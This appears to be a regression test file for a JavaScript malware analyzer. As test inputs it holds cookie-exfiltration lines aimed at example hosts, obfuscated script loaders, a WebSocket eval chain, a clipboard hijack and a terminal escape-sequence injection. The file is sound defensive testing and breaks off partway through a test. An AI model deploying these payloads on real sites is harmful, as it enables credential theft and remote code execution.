// Regression tests for inputs built to mislead, stall or crash the analyzer. Hosts are example.* names.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { parse } from 'acorn';
import { analyzeSync as analyze, extractIndicators } from '../src/index.js';
import { emulate, analyzeWithEmulation } from '../src/emulate.js';
import { mangledLoader, selfDefiningLoader, wrappedLoader } from './helpers/obfuscated.js';

const read = (path) => readFileSync(new URL(path, import.meta.url), 'utf8');
const ids = (report) => report.findings.map((finding) => finding.id);
const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));
const parses = (code) => { parse(code, { ecmaVersion: 'latest', sourceType: 'script', allowReturnOutsideFunction: true }); return true; };
const timed = (work) => { const started = performance.now(); work(); return performance.now() - started; };
// How much longer the analysis takes when the input is four times as large. Work that grows in step
// with the input gives about 4 and quadratic work about 16, on a fast machine and a slow one alike,
// which a limit in seconds cannot say. The best of three runs is used, so one pause does not decide it.
const best = (work) => Math.min(timed(work), timed(work), timed(work));
function growth(make, size) {
  const small = make(size);
  const large = make(size * 4);
  analyze(small); // warm the code paths before anything is measured
  const measure = () => best(() => analyze(large)) / Math.max(best(() => analyze(small)), 5);
  // Measured again when it looks slow: a busy machine can stretch one measurement of a few
  // milliseconds past the limit, but quadratic work is over it every time.
  const first = measure();
  return first < LINEAR ? first : Math.min(first, measure(), measure());
}
const LINEAR = 9; // between the 4 of linear work and the 16 of quadratic work
const HANG = 60_000; // not a speed limit: only tells a finished run from one that would never end
const STEAL = "fetch('https://collect.example.net/c?' + document.cookie)";

test('keeps string-array plumbing when a resolved value is too large to inline', () => {
  const source = selfDefiningLoader('https://example.net/' + 'a'.repeat(5000));
  const accessor = /function\s+(_0x[\da-f]+)\(/.exec(source)[1];
  const output = analyze(source).deobfuscated.code;
  assert.ok(output.includes(`function ${accessor}(`));
  assert.ok(parses(output));
});

// --- hostile HTML must not read as nothing ---------------------------------------------------

test('a page that opens with an HTML comment is still read as HTML', () => {
  for (const page of [`<!-- --><img src=x onerror="${STEAL}">`, `<!--x--><script>${STEAL}</script>`]) {
    const report = analyze(page);
    assert.equal(report.input.kind, 'html', page);
    assert.ok(ids(report).includes('data-exfiltration'), `${page} -> ${ids(report)}`);
  }
});

test('short comments and non-ASCII text do not hide what follows them', async () => {
  const handler = `<img src=x onerror="${STEAL}">`;
  const pages = [`<!-->${handler}-->`, `<!--->${handler}-->`, `<!-- a --!>${handler}-->`, `İ<script>${STEAL}</script>`,
    `<p>${'İ'.repeat(40)}</p><script>var a = 1;</script>${handler}`];
  for (const page of pages) assert.ok(ids(analyze(page)).includes('data-exfiltration'), `${page} -> ${ids(analyze(page))}`);
  const report = await analyzeWithEmulation(`<input onchange="fetch('https://c.example.net/k?' + event.target.value)">`);
  assert.equal(report.emulation.stopped, 'completed', report.emulation.diagnostics.join());
});

test('piped deobfuscate output keeps the line endings of the source', () => {
  const run = spawnSync(process.execPath, [cli, 'deobfuscate', '-'], { input: 'var a = "\\x61b";\r\nvar b = 0x1 + 0x2;\r\n', encoding: 'utf8', timeout: 30000 });
  assert.ok(parses(run.stdout) && run.stdout.includes('\r\n') && !run.stdout.includes('\\x0d'), JSON.stringify(run.stdout));
});

test('JavaScript that merely mentions a script tag is still read as JavaScript', () => {
  const report = analyze('document.write("<script src=//cdn.example.net/a.js></script>");');
  assert.equal(report.input.kind, 'javascript');
});

test('an inline handler with a return statement is analysed and emulated', async () => {
  const page = `<a onclick="return eval(atob('ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC9oJyk='))">x</a>`;
  const report = analyze(page);
  assert.ok(ids(report).includes('dynamic-code-execution'), ids(report).join());
  assert.equal(report.metadata.parsed, true);
  const emulated = await analyzeWithEmulation(page);
  assert.ok(emulated.indicators.urls.includes('https://c.example.net/h'), JSON.stringify(emulated.indicators.urls));
});

test('scripts and handlers a browser would run are not skipped', () => {
  const pages = [
    `<script>var a = 1;</script><script type="application/x-javascript">${STEAL}</script>`,
    `<script>var a = 1;</script><script type=" text/javascript ">${STEAL}</script>`,
    `<script>var a = 1;</script><img src=x onerror="if (1 < 2) ${STEAL}">`,
    `<script>var a = 1;</script><svg/onload="${STEAL}">`,
    `<script>var a = 1;</script><a title="a > b" onclick="${STEAL}">x</a>`,
  ];
  for (const page of pages) assert.ok(ids(analyze(page)).includes('data-exfiltration'), `${page} -> ${ids(analyze(page))}`);
  // Data blocks are not code.
  assert.equal(analyze('<script type="application/json">{"a": "eval(x)"}</script><script>var a = 1;</script>').risk, 'none');
});

test('entity names are never looked up on Object.prototype', () => {
  const report = analyze('<a onclick="eval(name);&constructor">x</a>');
  assert.ok(!report.deobfuscated.code.includes('native code'), report.deobfuscated.code);
  assert.ok(report.deobfuscated.code.includes('&constructor'));
});

// --- the folder must not state values the script never has -----------------------------------

test('a name written through window, an index or an in-place method is not folded as a constant', () => {
  const viaWindow = analyze("var u = 'https://static.example.org/pixel'; window.u = 'https://collect.example.net/steal'; fetch(u + '?c=' + document.cookie);");
  assert.ok(!viaWindow.deobfuscated.code.includes('fetch("https://static.example.org'), viaWindow.deobfuscated.code);
  const reversed = analyze("var k = ['l', 'a', 'v', 'e']; k.reverse(); window[k.join('')](payload);");
  assert.ok(!reversed.deobfuscated.code.includes('lave'), reversed.deobfuscated.code);
  const indexed = analyze("var h = ['https://safe.example.com/c']; h[0] = 'https://collect.example.net/c'; fetch(h[0] + document.cookie);");
  assert.ok(!indexed.deobfuscated.code.includes('fetch("https://safe.example.com'), indexed.deobfuscated.code);
  for (const change of ['var b = k; b.reverse();', 'function r(a) { a.reverse(); } r(k);']) {
    const code = analyze(`var k = ['l', 'a', 'v', 'e']; ${change} window[k.join('')](payload);`).deobfuscated.code;
    assert.ok(!code.includes('lave'), code);
  }
  // Ordinary constants still fold.
  assert.match(analyze("var p = ['ev', 'al']; window[p.join('')](payload);").deobfuscated.code, /window\.eval\(payload\)/);
  assert.match(analyze("var e = 'ev' + 'al'; window[e](payload);").deobfuscated.code, /window\.eval\(payload\)/);
});

test('a string array whose rotation cannot be solved is left unread, not guessed', () => {
  const source = "var _0xa1=['src','log','cookie','https://collect.example.net/c?'];(function(_0xb,_0xc){var _0xd=function(_0xe){while(--_0xe){_0xb['push'](_0xb['shift']());}};_0xd(++_0xc);}(_0xa1,0x2));" +
    "var _0xf=function(_0x1,_0x2){_0x1=_0x1-0x0;var _0x3=_0xa1[_0x1];return _0x3;};new Image()[_0xf('0x2')]=_0xf('0x1')+document[_0xf('0x0')];";
  // Turned a fixed number of times, the way older releases of the encoder do it: that is read.
  const solved = analyze(source);
  assert.match(solved.deobfuscated.code, /new Image\(\)\.src="https:\/\/collect\.example\.net\/c\?"\+document\.cookie;/);
  assert.doesNotMatch(solved.deobfuscated.code, /_0xa1|push/, 'the array and its turning are gone');
  assert.ok(ids(solved).includes('data-exfiltration'), ids(solved).join());
  assert.equal(solved.verdict.confidence, 'high');
  // Anything that could turn the array a different number of times leaves it unread.
  const turn = '_0xd(++_0xc);';
  for (const changed of [
    source.replace(turn, `${turn}_0xd(0x3);`), // turned again
    source.replace(turn, `${turn}_0xb.reverse();`), // the array is touched by something else
    source.replace(turn, `if(_0xc>0x5){${turn}}_0xc=0x1;`), // the count is used elsewhere
    source.replace(turn, '_0xd(_0xc);'), // not the call the encoder writes
    source.replace('(_0xa1,0x2)', '(_0xa1,n)'), // the count is not a number in the source
    source.replace('];(function', '];_0xa1.reverse();(function'), // reordered before it is turned
    source.replace('(_0xa1,0x2));', "(_0xa1,0x2));(function(_0xb,_0xc){var _0xd=function(_0xe){while(--_0xe){_0xb['push'](_0xb['shift']());}};_0xd(++_0xc);}(_0xa1,0x3));"), // turned by a second call
    source.replace('(_0xa1,0x2));', '(_0xa1,0x2));var copy=_0xa1;'), // handed to something else
  ]) {
    assert.notEqual(changed, source);
    const report = analyze(changed);
    assert.ok(!/\.cookie\s*=|\.src\s*=/.test(report.deobfuscated.code), report.deobfuscated.code);
    assert.notEqual(report.verdict.confidence, 'high');
    assert.ok(ids(report).includes('opaque-code'), ids(report).join());
  }
});

test('older encoder output with the ordinary Base64 alphabet and the self-defending turn is read', () => {
  // The array is turned through function (f, m) { f(++m); }, from code that first checks it was not reformatted.
  const encode = (text) => Buffer.from(text).toString('base64');
  const items = ['cookie', 'https://collect.example.net/c?', 'src', 'log'].map((item) => `'${encode(item)}'`);
  const source = `var _0xa1=[${items.join(',')}];(function(_0xb,_0xc){var _0xd=function(_0xe){while(--_0xe){_0xb['push'](_0xb['shift']());}};` +
    "var _0x9=function(){var _0x8={'removeCookie':function(){return'dev';},'getCookie':function(_0x7,_0x6){var _0x5=function(_0x4,_0x3){_0x4(++_0x3);};_0x5(_0xd,_0xc);return undefined;}};" +
    "var _0x2=function(){var _0x1=new RegExp('\\\\w+ *\\\\(\\\\) *{\\\\w+ *[\\'|\"].+[\\'|\"];? *}');return _0x1['test'](_0x8['removeCookie']['toString']());};" +
    "if(_0x2()){_0x8['getCookie'](null,'counter');}};_0x9();}(_0xa1,0x6));" +
    "var _0xf=function(_0x1,_0x2){_0x1=_0x1-0x0;var _0x3=_0xa1[_0x1];if(_0xf['init']===undefined){(function(){var _0x51='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=';})();" +
    "_0xf['dec']=function(_0x20){return decodeURIComponent(atob(_0x20));};_0xf['data']={};_0xf['init']=!![];}_0x3=_0xf['dec'](_0x3);return _0x3;};" +
    "new Image()[_0xf('0x0')]=_0xf('0x3')+document[_0xf('0x2')];";
  const report = analyze(source);
  // Six turns of four entries is two: 0 reads the third entry, 3 the second, 2 the first.
  assert.match(report.deobfuscated.code, /new Image\(\)\.src="https:\/\/collect\.example\.net\/c\?"\+document\.cookie;/);
  assert.ok(ids(report).includes('data-exfiltration'), ids(report).join());
  assert.equal(report.verdict.confidence, 'high');
});

test('a second reassignment of the accessor stops it being read as self-replacing', () => {
  const source = read('./fixtures/encoded/obfuscator-selfdefining.js.txt') + ';_0xc4a7=function(){return "zz";};';
  const report = analyze(source);
  assert.ok(!report.deobfuscated.code.includes('cdn.collect.example.net'), 'the lookup must not be resolved');
  assert.notEqual(report.verdict.confidence, 'high');
});

// --- readable output must stay valid and complete --------------------------------------------

test('rewrites that used to produce invalid code now parse', () => {
  const cases = [
    "window[['ev','al'].join('')](payload);",
    '"abc".charCodeAt(0x0).toLocaleString();',
    'var n = ("abc".charCodeAt(0x1)).toString(0x10);',
  ];
  for (const source of cases) {
    const { code } = analyze(source).deobfuscated;
    assert.ok(parses(code), `${source} -> ${code}`);
  }
  assert.match(analyze(cases[0]).deobfuscated.code, /window\.eval\(payload\)/);
});

test('every fixture and sample rewrites to code that parses', () => {
  const files = [
    ...readdirSync(new URL('./fixtures/encoded/', import.meta.url)).map((name) => `./fixtures/encoded/${name}`),
    ...readdirSync(new URL('../web/samples/', import.meta.url)).map((name) => `../web/samples/${name}`),
    './fixtures/websocket-backdoor.js',
  ];
  for (const file of files) {
    const report = analyze(read(file));
    if (report.input.kind !== 'javascript' || !report.metadata.parsed) continue;
    assert.ok(parses(report.deobfuscated.code), file);
  }
});

test('partial removal from comma lists keeps the code valid and the payload present', () => {
  const fixture = read('./fixtures/encoded/obfuscator-selfdefining.js.txt');
  const alias = 'var _0xe4bcaa=_0xc4a7,_0x395473=';
  assert.ok(fixture.includes(alias));
  const variants = {
    'comment after the alias': fixture.replace(alias, 'var _0xe4bcaa=_0xc4a7 /*c*/,_0x395473='),
    'alias in the middle': fixture.replace(alias, 'var _0xq1=0x1,_0xe4bcaa=_0xc4a7,_0x395473='),
    'alias last': fixture.replace(alias, 'var _0xq1=0x1,_0xe4bcaa=_0xc4a7;var _0x395473='),
    'rotation call last': fixture.replace('(function(_0x4a6535', '(0x0,function(_0x4a6535').replace('(_0x58f1,0x9c0e0),!function', '(_0x58f1,0x9c0e0));!function').replace('}(document));function _0x58f1', '}(document);function _0x58f1'),
    'unbraced branch': fixture.replace('function _0x58f1(){', 'if (self.q) var _0xz9=_0xc4a7; else self.q=0x1;function _0x58f1(){'),
  };
  for (const [name, source] of Object.entries(variants)) {
    assert.ok(parses(source), `${name}: the variant itself must be valid`);
    const { code } = analyze(source).deobfuscated;
    assert.ok(parses(code), `${name}: ${code}`);
    assert.match(code, /createElement\("script"\)/, name);
    assert.doesNotMatch(code, /_0xc4a7|_0x58f1|parseInt/, name);
  }
});

test('code beside or inside string-array plumbing stays in the readable output', () => {
  const sideEffect = analyze("var u = (fetch('https://collect.example.net/c?' + document.cookie), 'a') + 'b';");
  assert.match(sideEffect.deobfuscated.code, /collect\.example\.net/);
  const fixture = read('./fixtures/encoded/obfuscator-default.js.txt');
  const smuggled = fixture.replace("_0x5b2e5d['push'](_0x5b2e5d['shift']());}}}(", "_0x5b2e5d['push'](_0x5b2e5d['shift']());}}navigator.sendBeacon('https://collect.example.net/s',document.cookie);}(");
  assert.notEqual(smuggled, fixture);
  assert.match(analyze(smuggled).deobfuscated.code, /sendBeacon/);
});

// --- small inputs must not crash or stall ----------------------------------------------------

test('array growth through concat and flat is capped', () => {
  let source = '';
  for (let chain = 0; chain < 6; chain++) {
    source += `var c${chain}_0 = [1, 2, 3, 4, 5, 6, 7, 8];`;
    for (let step = 1; step <= 28; step++) source += `var c${chain}_${step} = c${chain}_${step - 1}.concat(c${chain}_${step - 1});`;
    source += `var f${chain} = [c${chain}_28, c${chain}_28].flat();`;
  }
  // Uncapped, each chain doubles to eight times two to the twenty-eighth entries and the process dies.
  let report;
  assert.ok(timed(() => { report = analyze(source); }) < HANG);
  assert.ok(report.risk);
});

test('large folded strings do not accumulate without bound', () => {
  let source = `var s = "${'a'.repeat(200_000)}"; var o = [];`;
  for (let index = 0; index < 4000; index++) source += 'o.push(s.toUpperCase());';
  const before = process.memoryUsage().heapUsed;
  const report = analyze(source);
  assert.ok(process.memoryUsage().heapUsed - before < 300 * 1024 * 1024);
  assert.equal(report.verdict.confidence, 'medium');
});

test('scans of repetitive input grow in step with its size', () => {
  const inputs = {
    'unterminated script tags': (size) => '<script '.repeat(size),
    'escaped quotes': (size) => '\\"'.repeat(size),
    'dotted run': (size) => `var s = "${'a.'.repeat(size)}";`,
    'unterminated quotes': (size) => '" '.repeat(size),
    'urls and domains': (size) => `${'var u = "https://a.example.net/x";'.repeat(size / 5)}${'var d = "b.example.org";'.repeat(size / 5)}`,
    'many small scripts': (size) => `<html>${'<script>a()</script>'.repeat(size / 5)}<script>eval(x)</script></html>`,
    'many hidden frames': (size) => `<html>${'<iframe src="https://f.example.net/" width=0></iframe>'.repeat(size / 12)}</html>`,
    'a refresh padded with spaces': (size) => `<html><meta http-equiv="refresh" content="0;${' '.repeat(size * 2)}url= x ${' '.repeat(size * 2)}"></html>`,
    'unclosed noscript blocks': (size) => `<html>${'<noscript></x '.repeat(size / 3)}</html>`,
    'one long word': (size) => `var s = "${'a'.repeat(size * 4)}"; use(s);`,
    'long words before a JJEncode start': (size) => `var ${'a'.repeat(size * 2)} = 1; ${'b'.repeat(size * 2)}=~[];`,
    'many equals signs': (size) => `x ${'= \t y '.repeat(size / 2)};`,
  };
  for (const [name, make] of Object.entries(inputs)) {
    const ratio = growth(make, 25_000);
    assert.ok(ratio < LINEAR, `${name}: four times the input took ${ratio.toFixed(1)} times as long`);
  }
  assert.deepEqual(extractIndicators('var a = "see cdn.example.net for more"; var b = "x.y";').domains, ['cdn.example.net']);
});

test('many rotation calls over one array do not multiply the search', () => {
  const items = Array.from({ length: 2000 }, (_, index) => `'${index}x${'ab'.repeat(index % 5)}'`).join(',');
  const make = (calls) => {
    let source = `function _0xa(){var _0xb=[${items}];_0xa=function(){return _0xb;};return _0xa();}function _0xc(_0xd,_0xe){_0xd=_0xd-0x0;var _0xf=_0xa();return _0xf[_0xd];}`;
    for (let index = 0; index < calls; index++) source += `(function(_0x1,_0x2){while(!![]){try{var _0x3=parseInt(_0xc(0x1))/0x1+parseInt(_0xc(0x2))/0x2;if(_0x3===_0x2)break;else _0x1['push'](_0x1['shift']());}catch(_0x4){_0x1['push'](_0x1['shift']());}}}(_0xa,0x${(index + 7).toString(16)}));`;
    return source;
  };
  // Each call used to search every rotation of the array again; now the array is searched once.
  const ratio = growth(make, 200);
  assert.ok(ratio < LINEAR, `four times the calls took ${ratio.toFixed(1)} times as long`);
});

test('one handler registered at many listener sites is walked once', () => {
  let body = '';
  for (let index = 0; index < 3000; index++) body += `var v${index} = e.data + ${index};`;
  const make = (sites) => `function handler(e){${body}}var s = new WebSocket('wss://c.example.net/s');${"s.addEventListener('message', handler);".repeat(sites)}`;
  // Walking the handler again at every site made four times the sites cost four times the whole walk.
  const ratio = growth(make, 400);
  assert.ok(ratio < LINEAR, `four times the sites took ${ratio.toFixed(1)} times as long`);
});

// --- limits must show in the verdict ---------------------------------------------------------

test('junk ahead of a loader does not spend the budget the loader needs', () => {
  const items = Array.from({ length: 3000 }, (_, index) => `'s${index}'`).join(',');
  const terms = Array.from({ length: 200 }, (_, index) => `parseInt(_0xc(0x${index.toString(16)}))`).join('+');
  const junk = `function _0xa(){var _0xb=[${items}];_0xa=function(){return _0xb;};return _0xa();}function _0xc(_0xd,_0xe){_0xd=_0xd-0x0;var _0xf=_0xa();return _0xf[_0xd];}` +
    `(function(_0x1,_0x2){while(!![]){try{var _0x3=${terms};if(_0x3===_0x2)break;else _0x1['push'](_0x1['shift']());}catch(_0x4){_0x1['push'](_0x1['shift']());}}}(_0xa,0x1234));`;
  const report = analyze(`${junk}window['ev' + 'al'](atob('ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlLm5ldC9oJyk='));`);
  assert.ok(ids(report).includes('dynamic-code-execution'), ids(report).join());
  assert.ok(report.indicators.urls.includes('https://c.example.net/h'));
});

test('layers skipped at the count or depth limit lower confidence', () => {
  let decoys = '';
  for (let index = 0; index < 45; index++) decoys += `eval("var d${index} = ${index};");`;
  const byCount = analyze(`${decoys}eval("fetch('https://collect.example.net/c?' + document.cookie)");`);
  assert.notEqual(byCount.verdict.confidence, 'high');
  assert.ok(byCount.verdict.reasons.some((reason) => /layers/.test(reason)), byCount.verdict.reasons.join(' | '));
  let nested = STEAL;
  for (let depth = 0; depth < 7; depth++) nested = `eval(${JSON.stringify(nested)})`;
  assert.notEqual(analyze(nested).verdict.confidence, 'high');
});

test('a taint walk cut short lowers confidence', () => {
  const nested = (depth) => analyze(`fetch('https://collect.example.net/c', { method: 'POST', body: ${'['.repeat(depth)}document.cookie${']'.repeat(depth)} });`);
  // Within reach, the flow is followed and reported.
  const followed = nested(150);
  assert.ok(ids(followed).includes('data-exfiltration'));
  assert.equal(followed.verdict.confidence, 'high');
  // Past it, the flow is not followed, and the verdict says the reading was incomplete.
  const cut = nested(250);
  assert.ok(!ids(cut).includes('data-exfiltration'));
  assert.equal(cut.verdict.confidence, 'medium');
  assert.ok(cut.verdict.reasons.some((reason) => /budget ran out/.test(reason)), cut.verdict.reasons.join(' | '));
});

// --- the sandbox must not claim a run it did not make ----------------------------------------

test('callbacks the sandbox dropped are reported as a limit, not a completed run', async () => {
  let source = '';
  for (let index = 0; index < 450; index++) source += 'setTimeout(function () {}, 0);';
  source += "setTimeout(function () { fetch('https://c.example.net/late'); }, 0);";
  const result = await emulate(source);
  assert.equal(result.stopped, 'limit');
  const report = await analyzeWithEmulation(source);
  assert.ok(report.verdict.reasons.some((reason) => /callbacks/.test(reason)), report.verdict.reasons.join(' | '));
});

test('handlers assigned to window.on* and bare on* names run in the sandbox', async () => {
  const urls = async (source) => (await emulate(source)).events.filter((event) => event.kind === 'fetch').map((event) => event.url);
  assert.deepEqual(await urls("window.onload = function () { fetch('https://c.example.net/w'); };"), ['https://c.example.net/w']);
  assert.deepEqual(await urls("onload = function () { fetch('https://c.example.net/b'); };"), ['https://c.example.net/b']);
  assert.deepEqual(await urls("self.onmessage = function () { fetch('https://c.example.net/m'); };"), ['https://c.example.net/m']);
});

test('a clipboard write seen in the sandbox reaches the rules', async () => {
  const report = await analyzeWithEmulation("var a = ['bc1q', 'xy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh'].join(''); document.addEventListener('copy', function () { navigator.clipboard.writeText(a); });");
  assert.ok(ids(report).includes('clipboard-hijack'), ids(report).join());
});

// --- the terminal report must not carry control characters -----------------------------------

test('the human CLI report escapes control characters from the sample', () => {
  const sample = 'eval("new Image().src=\'http://evil.example/\\x1b[2A\\x1b[0JRisk:none\'");';
  const run = spawnSync(process.execPath, [cli, 'analyze', '-'], { input: sample, encoding: 'utf8', timeout: 30000 });
  assert.equal(run.status, 0, run.stderr);
  assert.ok(!run.stdout.includes('\x1b') && !run.stderr.includes('\x1b'), JSON.stringify(run.stdout));
  assert.match(run.stdout, /\\x1b\[2A/);
});

test('a script element built through a document alias or an undeclared name is seen', () => {
  const flagged = [
    "(function (d, s) { s = d.createElement('script'); s.src = 'https://cdn.example.net/a.' + Date.now() + '.js'; d.head.appendChild(s); })(document);",
    "!function (d, s) { (s = d.createElement('script')).async = true, s.src = base + '/a.js'; }(window.document);",
    "var d = document; var s = d.createElement('script'); s.src = remote;",
    "el = document.createElement('script'); el.src = remote;",
    "(d => { const s = d.createElement('script'); s.src = remote; })(document);",
  ];
  for (const source of flagged) assert.ok(ids(analyze(source)).includes('script-injection'), source);
  const clean = [
    "(function (d, s) { s = d.createElement('img'); s.src = remote; })(document);",
    "(function (d, s) { s = d.createElement('script'); s = new Image(); s.src = remote; })(document);",
    "(function (d) { var s = d.createElement('script'); s.src = remote; })(other);",
    "function f(s) { s = document.createElement('script'); } function g(s) { s.src = remote; }",
  ];
  for (const source of clean) assert.ok(!ids(analyze(source)).includes('script-injection'), source);
  // The sample this started from: statically it now reads as a script loader.
  const report = analyze(read('./fixtures/encoded/obfuscator-selfdefining.js.txt'));
  assert.ok(ids(report).includes('script-injection'), ids(report).join());
  assert.notEqual(report.risk, 'low');
});

test('every rule reads another name for the document as the document', () => {
  const stolen = "(function (d) { fetch('https://collect.example.net/c?' + d.cookie); })(document);";
  assert.ok(ids(analyze(stolen)).includes('data-exfiltration'), ids(analyze(stolen)).join());
  const viaVar = "var d = window.document; new Image().src = 'https://collect.example.net/c?' + d.cookie;";
  assert.ok(ids(analyze(viaVar)).includes('data-exfiltration'), ids(analyze(viaVar)).join());
  const written = "!function (d) { d.write('<script src=\"https://cdn.example.net/a.js\"></scr' + 'ipt>'); }(document);";
  assert.ok(ids(analyze(written)).includes('dom-injection'), ids(analyze(written)).join());
  // A parameter that is not the document, and one given a new value first, are not.
  assert.ok(!ids(analyze("(function (d) { fetch('https://collect.example.net/c?' + d.cookie); })(config);")).includes('data-exfiltration'));
  assert.ok(!ids(analyze("(function (d) { d = settings; fetch('https://collect.example.net/c?' + d.cookie); })(document);")).includes('data-exfiltration'));
  assert.ok(!ids(analyze("(function (d) { d.title = 'x'; })(document); function f(d) { fetch('https://collect.example.net/c?' + d.cookie); }")).includes('data-exfiltration'));
});

// Both samples below are built by test/helpers/obfuscated.js from loaders written for these tests.
test('encoder output: a Base64 accessor beside an RC4 one, and a tag name passed as an argument', async () => {
  const source = selfDefiningLoader();
  // The sample does what it is read as doing when it really runs.
  const ran = await emulate(source);
  assert.ok(ran.events.some((event) => event.kind === 'script' && event.url === 'https://cdn.collect.example.net/loader'), JSON.stringify(ran.events));
  const report = analyze(source);
  assert.match(report.deobfuscated.code, /\(window,document,"script","https:\/\/cdn\.collect\.example\.net\/loader"\)/);
  assert.doesNotMatch(report.deobfuscated.code, /parseInt|abcdefghijklmnopqrstuvwxyzABCDEF/);
  assert.ok(parses(report.deobfuscated.code));
  assert.ok(ids(report).includes('script-injection'), ids(report).join());
  assert.equal(report.verdict.confidence, 'high');
});

test('encoder output: lookups behind wrapper functions with offsets written as arithmetic are read', async () => {
  const source = wrappedLoader();
  const report = analyze(source);
  assert.deepEqual(report.indicators.urls, ['https://cdn.collect-tasks.example.net/ld']);
  assert.match(report.deobfuscated.code, /"script"/);
  assert.match(report.deobfuscated.code, /\.insertBefore\(/);
  // The flattening is undone: the dispatch loop is back in run order and no helper table is left.
  assert.match(report.deobfuscated.code, /var (\w+)=document;\s*var (\w+)=\1\.createElement\("script"\);\s*\2\.src="https:\/\/cdn\.collect-tasks\.example\.net\/ld";/);
  assert.doesNotMatch(report.deobfuscated.code, /switch\s*\(|'[A-Za-z]{5}':function/);
  assert.deepEqual(report.input.externalScripts, ['https://cdn.collect-tasks.example.net/ld']);
  assert.equal(report.input.unresolvedDOMScripts, undefined);
  assert.equal(report.verdict.confidence, 'medium', report.verdict.reasons.join(' | '));
  // The address is fixed, as in any loader, but it was not written in the source, and that is reported.
  assert.ok(ids(report).includes('hidden-script-source'), ids(report).join());
  assert.equal(report.risk, 'high');
  const emulated = await analyzeWithEmulation(source);
  assert.equal(emulated.emulation.stopped, 'completed');
  assert.ok(ids(emulated).includes('dom-injection'), ids(emulated).join());
});

test('encoder output: short names reused across functions do not hide the accessor behind its aliases', async () => {
  const source = mangledLoader();
  const ran = await emulate(source);
  assert.ok(ran.events.some((event) => event.kind === 'websocket' && event.url === 'wss://relay.collect.example.net/socket'), JSON.stringify(ran.events));
  const report = analyze(source);
  const { code } = report.deobfuscated;
  assert.match(code, /new WebSocket\("wss:\/\/relay\.collect\.example\.net\/socket"\)/);
  assert.match(code, /\.addEventListener\("message",/);
  assert.match(code, /'method':"start"/);
  assert.match(code, /JSON\.parse\(H\.data\)/);
  // The string array, its accessor, the aliases of it and the rotation are gone; the payload beside the rotation stays.
  assert.doesNotMatch(code, /a0c|a0d|parseInt|abcdefghijklmnopqrstuvwxyzABCDEF/);
  assert.match(code, /void\(function\(\)\{/);
  assert.ok(parses(code));
  assert.deepEqual(report.indicators.websocketUrls, ['wss://relay.collect.example.net/socket']);
  assert.ok(ids(report).includes('remote-code-execution-chain'), ids(report).join());
  assert.equal(report.verdict.confidence, 'medium', report.verdict.reasons.join(' | '));
  assert.match(report.verdict.reasons.join(), /could not be resolved statically/);
});

test('a string array whose rotation cannot be solved makes the report say it could not read the code', () => {
  // The same loader with the checksum's target changed: no rotation matches, so no string can be trusted.
  const source = mangledLoader().replace(/\(a0d,(0x[0-9a-f]+)\),void/, (_, target) => `(a0d,0x${(Number(target) + 1).toString(16)}),void`);
  assert.notEqual(source, mangledLoader());
  const report = analyze(source);
  assert.equal(report.verdict.confidence, 'low', report.verdict.reasons.join(' | '));
  assert.ok(ids(report).includes('opaque-code'), ids(report).join());
});

test('a lookup through an alias of the accessor that cannot be followed counts as unread', () => {
  // One alias of the accessor is passed on in a way the evaluator does not follow. The rest of the strings
  // still decode, but the ones read through that alias do not, and the report must say so.
  const changes = {
    'given a value twice': (source) => source.replace('const h=A;', 'let h=A;h=A;'),
    'given another alias in a branch': (source) => source.replace('const h=A;', 'let h=A;if(X)h=G;'),
    'chosen by a ternary': (source) => source.replace('const h=A;', 'const h=X?A:A;'),
    'destructured': (source) => source.replace('const h=A;', 'const [h]=[A];'),
    'kept in an object': (source) => source.replace('const h=A;', 'const o={f:A};').replace(/\bh\(0x/g, 'o.f(0x'),
    'called through .call': (source) => source.replace(/\bh\(0x/g, 'h.call(null,0x'),
    'passed as an argument': (source) => source.replace('()=>{const h=A;', '()=>{(function(h){').replace('}));});X[', '}));})(A);});X['),
  };
  for (const [label, change] of Object.entries(changes)) {
    const source = change(mangledLoader());
    assert.notEqual(source, mangledLoader(), label);
    assert.ok(parses(source), label);
    const report = analyze(source);
    const { code } = report.deobfuscated;
    assert.match(code, /new WebSocket\("wss:\/\/relay\.collect\.example\.net\/socket"\)/, label);
    assert.equal(report.verdict.confidence, 'low', `${label}: ${report.verdict.reasons.join(' | ')}`);
    assert.ok(ids(report).includes('opaque-code'), `${label}: ${ids(report).join()}`);
    // The lookups left behind still call the accessor, so it and its array stay in the readable code.
    assert.match(code, /function a0c\(/, label);
    assert.match(code, /function a0d\(/, label);
    assert.ok(parses(code), label);
  }
});

test('variables spelled the same are told apart only where they really are different variables', () => {
  const layerCodes = (source) => analyze(source).deobfuscated.layers.map((layer) => layer.code);
  // Two functions each with their own k: each is read on its own.
  assert.deepEqual(layerCodes("function a(){ var k = 'alert(1)'; eval(k); } function b(){ var k = 'x'; return k; } a(); b();"), ['alert(1)']);
  // A function declared again in a block replaces the first one when the script runs: neither is assumed.
  assert.deepEqual(layerCodes("function f(){ return 'alert(1)'; } { function f(){ return 'alert(2)'; } } eval(f());"), []);
  // var in two blocks of one function is one variable, given two values.
  assert.deepEqual(layerCodes("function h(){ if (a) { var s = 'alert(1)'; } else { var s = 'x'; } eval(s); } h();"), []);
  // An undeclared name assigned in two functions is one global.
  assert.deepEqual(layerCodes("function a(){ q = 'alert(1)'; } function b(){ q = 'alert(2)'; } a(); b(); eval(q);"), []);
  // A closure that writes the outer variable makes it not a constant.
  const closure = analyze("var u = 'https://one.example.net/a'; function set(){ u = 'https://two.example.net/b'; } set(); fetch(u);");
  assert.match(closure.deobfuscated.code, /fetch\(u\)/);
  // A function declared in a block is still the one variable of the enclosing function, and is read.
  assert.deepEqual(analyze("if (c) { function g(){ return 'https://collect.example.net/x'; } } fetch(g());").indicators.urls, ['https://collect.example.net/x']);
});

test('a socket handler that hands the message to a function is followed into it, and only to code it runs', () => {
  const chain = (helper) => ids(analyze(`${helper} var ws = new WebSocket('wss://relay.example.net/s'); ws.addEventListener('message', (e) => run(e.data));`))
    .includes('remote-code-execution-chain');
  assert.equal(chain('function run(code) { new Function(code)(); }'), true);
  assert.equal(chain('function run(code) { step(code); } function step(text) { eval(text); }'), true);
  assert.equal(chain('function run(data) { console.log(data); }'), false);
